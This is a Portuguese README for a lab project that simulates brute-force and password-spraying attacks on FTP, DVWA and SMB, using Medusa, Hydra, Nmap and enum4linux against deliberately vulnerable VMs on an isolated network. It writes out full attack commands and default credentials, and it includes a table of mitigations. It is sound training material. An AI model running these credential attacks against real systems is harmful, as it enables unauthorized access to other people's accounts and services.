# Laboratório de Força Bruta com Kali Linux e Medusa

> Projeto prático de auditoria de segurança em ambiente controlado, simulando ataques de força bruta contra serviços FTP, aplicação web (DVWA) e SMB, com foco em compreensão da técnica, documentação do processo e proposição de mitigações.

⚠️ **Aviso legal**: todos os testes aqui descritos foram realizados **exclusivamente em ambiente isolado e de propriedade do autor** (máquinas virtuais locais, rede host-only, sem acesso à internet ou a terceiros), utilizando sistemas **propositalmente vulneráveis** (Metasploitable 2 e DVWA), criados para fins educacionais. Realizar esses mesmos ataques contra sistemas de terceiros sem autorização expressa é crime (Lei nº 12.737/2012 e Art. 154-A do Código Penal brasileiro).

---

## Sumário

1. [Objetivos](#objetivos)
2. [Arquitetura do laboratório](#arquitetura-do-laboratório)
3. [Configuração do ambiente](#configuração-do-ambiente)
4. [Reconhecimento (Nmap)](#reconhecimento-nmap)
5. [Cenário 1 — Força bruta em FTP](#cenário-1--força-bruta-em-ftp)
6. [Cenário 2 — Automação de tentativas no DVWA](#cenário-2--automação-de-tentativas-no-dvwa)
7. [Cenário 3 — Password spraying em SMB](#cenário-3--password-spraying-em-smb)
8. [Wordlists utilizadas](#wordlists-utilizadas)
9. [Recomendações de mitigação](#recomendações-de-mitigação)
10. [Aprendizados](#aprendizados)
11. [Referências](#referências)

---

## Objetivos

- Compreender na prática como funcionam ataques de força bruta/dicionário contra diferentes serviços (FTP, HTTP, SMB).
- Utilizar o **Medusa** como ferramenta principal de auditoria de credenciais.
- Praticar reconhecimento de rede com **Nmap** e enumeração de usuários SMB com **enum4linux**.
- Documentar todo o processo de forma clara, reprodutível e orientada a boas práticas.
- Propor contramedidas reais aplicáveis a ambientes corporativos.

---

## Arquitetura do laboratório

| Máquina | Função | IP (exemplo) |
|---|---|---|
| Kali Linux | Máquina atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, DVWA*) | 192.168.56.20 |

\* O Metasploitable 2 já traz diversos serviços vulneráveis. O DVWA pode rodar nele mesmo (via Apache/MySQL) ou em uma terceira VM/container dedicado — ambas as opções são válidas.

**Rede**: configurada como **Host-Only Adapter** no VirtualBox, isolando completamente o laboratório da rede física/internet. Isso garante que nenhum tráfego de ataque saia do ambiente controlado.

```
[ Kali Linux ] <---- Rede Host-Only (192.168.56.0/24) ----> [ Metasploitable 2 + DVWA ]
```

---

## Configuração do ambiente

1. No VirtualBox, criar uma rede host-only:
   `Arquivo > Gerenciador de Rede Host-Only > Criar` (ex: `vboxnet0`, com DHCP habilitado ou IP fixo manual).
2. Nas configurações de rede de **ambas** as VMs, selecionar **Adaptador Somente-Anfitrião (Host-Only)** e vincular à rede criada.
3. Validar conectividade:
   ```bash
   # No Kali
   ip a
   ping -c 4 192.168.56.20
   ```
4. Instalar/validar as ferramentas no Kali (geralmente já vêm por padrão):
   ```bash
   sudo apt update
   sudo apt install -y medusa nmap enum4linux smbclient hydra
   ```

---

## Reconhecimento (Nmap)

Antes de qualquer ataque, é fundamental mapear os serviços ativos no alvo:

```bash
nmap -sV -p- -T4 192.168.56.20
```

Serviços tipicamente identificados no Metasploitable 2:

```
21/tcp   open  ftp      vsftpd 2.3.4
22/tcp   open  ssh
80/tcp   open  http     Apache
139/tcp  open  netbios-ssn Samba
445/tcp  open  microsoft-ds Samba
3306/tcp open  mysql
```

---

## Cenário 1 — Força bruta em FTP

**Objetivo**: obter credenciais válidas do serviço FTP (vsftpd) via ataque de dicionário.

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

Parâmetros:
- `-h` : host alvo
- `-U` : lista de usuários
- `-P` : lista de senhas
- `-M` : módulo (ftp)

**Validação de acesso** (após encontrar credencial válida):

```bash
ftp 192.168.56.20
# usuário: msfadmin / senha: msfadmin (credencial padrão conhecida do Metasploitable 2)
```

**Evidência**: salvar prints da saída do Medusa mostrando `ACCOUNT FOUND` em `/images/ftp-medusa.png`.

---

## Cenário 2 — Automação de tentativas no DVWA

**Objetivo**: automatizar tentativas de login no formulário web do DVWA (nível de segurança "low"), simulando um ataque de força bruta contra autenticação web.

1. Capturar a requisição de login do DVWA (via navegador/Burp) para identificar os campos do formulário (`username`, `password`, `Login`) e o cookie de sessão (`PHPSESSID`) + token anti-CSRF, se aplicável.

2. Exemplo de comando com Medusa (módulo `http`):

```bash
medusa -h 192.168.56.20 -u admin -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m FAIL:"Login failed"
```

> Observação: a sintaxe exata do módulo `http`/`web-form` do Medusa pode variar de versão. Uma alternativa amplamente documentada e mais estável para formulários web é o **Hydra**:

```bash
hydra -l admin -P wordlists/senhas.txt 192.168.56.20 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -c 1 -t 1 -C "PHPSESSID=<valor_da_sessao>"
```

**Validação**: confirmar login bem-sucedido manualmente no navegador com a credencial encontrada (padrão do DVWA: `admin` / `password`).

**Evidência**: print do terminal + print da tela logada do DVWA em `/images/dvwa-login.png`.

---

## Cenário 3 — Password spraying em SMB com enumeração de usuários

**Objetivo**: primeiro enumerar usuários válidos no serviço Samba, depois testar **uma mesma senha comum contra vários usuários** (password spraying), técnica que reduz o risco de bloqueio de conta por tentativas excessivas em um único usuário.

### 3.1 Enumeração de usuários

```bash
enum4linux -U 192.168.56.20
```

ou, via `rpcclient`/`smbclient`:

```bash
smbclient -L 192.168.56.20 -N
```

Salvar os usuários encontrados em `wordlists/usuarios_smb.txt`.

### 3.2 Password spraying com Medusa

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "msfadmin" -M smbnt
```

Diferente do brute force tradicional (muitas senhas por usuário), aqui fixamos **uma senha** (`-p`) e testamos contra **vários usuários** (`-U`), o que caracteriza o *spraying*.

**Validação**:

```bash
smbclient //192.168.56.20/tmp -U usuario_encontrado%senha_encontrada
```

**Evidência**: print da saída do Medusa + print do acesso ao compartilhamento SMB em `/images/smb-spray.png`.

---

## Wordlists utilizadas

Disponíveis em `/wordlists`:

- `usuarios.txt` — usuários comuns/padrões (ex: `msfadmin`, `admin`, `root`, `postgres`).
- `senhas.txt` — senhas fracas e padrões conhecidos (ex: `123456`, `password`, `msfadmin`).

> Essas listas são propositalmente pequenas e simples para fins didáticos. Em um cenário profissional real, utiliza-se listas robustas como `rockyou.txt` (já incluída no Kali em `/usr/share/wordlists/`).

---

## Recomendações de mitigação

| Vetor | Recomendação |
|---|---|
| FTP | Desativar FTP anônimo/texto-claro; migrar para SFTP/FTPS; bloquear por IP com `fail2ban`; usar senhas fortes e MFA onde possível. |
| Aplicações Web (login) | Implementar *rate limiting* e bloqueio progressivo de tentativas; usar CAPTCHA após N falhas; exigir senhas fortes; habilitar MFA; usar WAF. |
| SMB | Desativar SMBv1; restringir enumeração anônima (null sessions); política de bloqueio de conta após tentativas falhas; segmentação de rede; monitorar logs de autenticação (SIEM). |
| Geral | Política de senhas fortes + rotação; monitoramento e alertas de múltiplas tentativas falhas; princípio do menor privilégio; testes de segurança periódicos (pentest/red team autorizados). |

---

## Aprendizados

- Ataques de força bruta são simples de executar, mas sua eficácia depende diretamente de políticas fracas de senha e ausência de controles de limitação de tentativas.
- O *password spraying* é mais furtivo que o brute force tradicional, pois evita bloqueios por excesso de tentativas em uma única conta — por isso é amplamente usado em ataques reais.
- Reconhecimento (Nmap/enum4linux) é etapa essencial antes de qualquer tentativa de ataque, pois direciona o esforço para os serviços e usuários corretos.
- Medidas simples (rate limiting, MFA, desativar protocolos legados como SMBv1 e FTP anônimo) reduzem drasticamente a superfície de ataque.

---

## Referências

- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual oficial](https://nmap.org/book/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Kali Linux – Site oficial](https://www.kali.org/)
- [Metasploitable 2 – Documentação (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

*Projeto desenvolvido para fins exclusivamente educacionais, como parte de desafio prático de estudo em segurança ofensiva.*
